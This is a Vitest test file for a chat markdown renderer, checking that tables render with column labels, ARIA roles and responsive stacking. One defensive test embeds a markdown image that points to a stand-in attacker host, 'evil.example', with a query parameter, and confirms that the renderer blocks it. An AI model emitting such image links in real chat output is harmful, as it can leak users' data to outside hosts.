import { describe, it, expect } from "vitest";
import React from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { ChatMarkdown as SafeMarkdown } from "@/components/rich/RichMarkdown";
import { DataTable } from "@/lib/responsiveTable";

const md = `Here you go:

| Chapter | Theme | Pages |
|---|---|---|
| 1 | Loss of **home** | 12 |
| 2 | Arrival |  |
`;

describe("Chat tables fit any screen", () => {
  it("renders a markdown table as a real table, not raw pipes", () => {
    const html = renderToStaticMarkup(<SafeMarkdown>{md}</SafeMarkdown>);
    expect(html).toContain("<table");
    expect(html).not.toContain("|---|");
    expect(html).toContain("<strong>home</strong>");
  });

  it("labels every cell with its column and restores table roles", () => {
    const html = renderToStaticMarkup(<SafeMarkdown>{md}</SafeMarkdown>);
    expect(html).toContain('data-label="Chapter"');
    expect(html).toContain('data-label="Theme"');
    expect(html).toContain('data-label="Pages"');
    expect(html).toMatch(/<table[^>]*role="table"/);
    expect(html).toMatch(/<tr[^>]*role="row"/);
    expect(html).toMatch(/<td[^>]*role="cell"/);
  });

  it("wraps it in a named, focusable box that may stack (3+ columns)", () => {
    const html = renderToStaticMarkup(<SafeMarkdown>{md}</SafeMarkdown>);
    expect(html).toContain('class="cc-table-wrap not-prose"');
    expect(html).toMatch(/class="cc-table-scroll" data-stack="" role="region" aria-label="Table: Chapter, Theme, Pages" tabindex="0"/);
  });

  it("keeps 2-column tables as tables (no stacking)", () => {
    const html = renderToStaticMarkup(<SafeMarkdown>{"| A | B |\n|---|---|\n| 1 | 2 |"}</SafeMarkdown>);
    expect(html).toContain("<table");
    expect(html).not.toContain("data-stack");
  });

  it("still blocks external images inside table cells", () => {
    const html = renderToStaticMarkup(<SafeMarkdown>{"| A | B | C |\n|---|---|---|\n| ![x](https://evil.example/?d=1) | 2 | 3 |"}</SafeMarkdown>);
    expect(html).not.toContain("evil.example");
    expect(html).toContain("external image blocked");
  });

  it("structured comparison: blank first header becomes the row title", () => {
    const html = renderToStaticMarkup(<DataTable columns={["", "Book A", "Book B"]} rows={[["Length", "300", "450"]]} />);
    expect(html).toMatch(/<td role="cell">Length<\/td>/);
    expect(html).toContain('data-label="Book A"');
    expect(html).toContain("data-stack");
  });
});
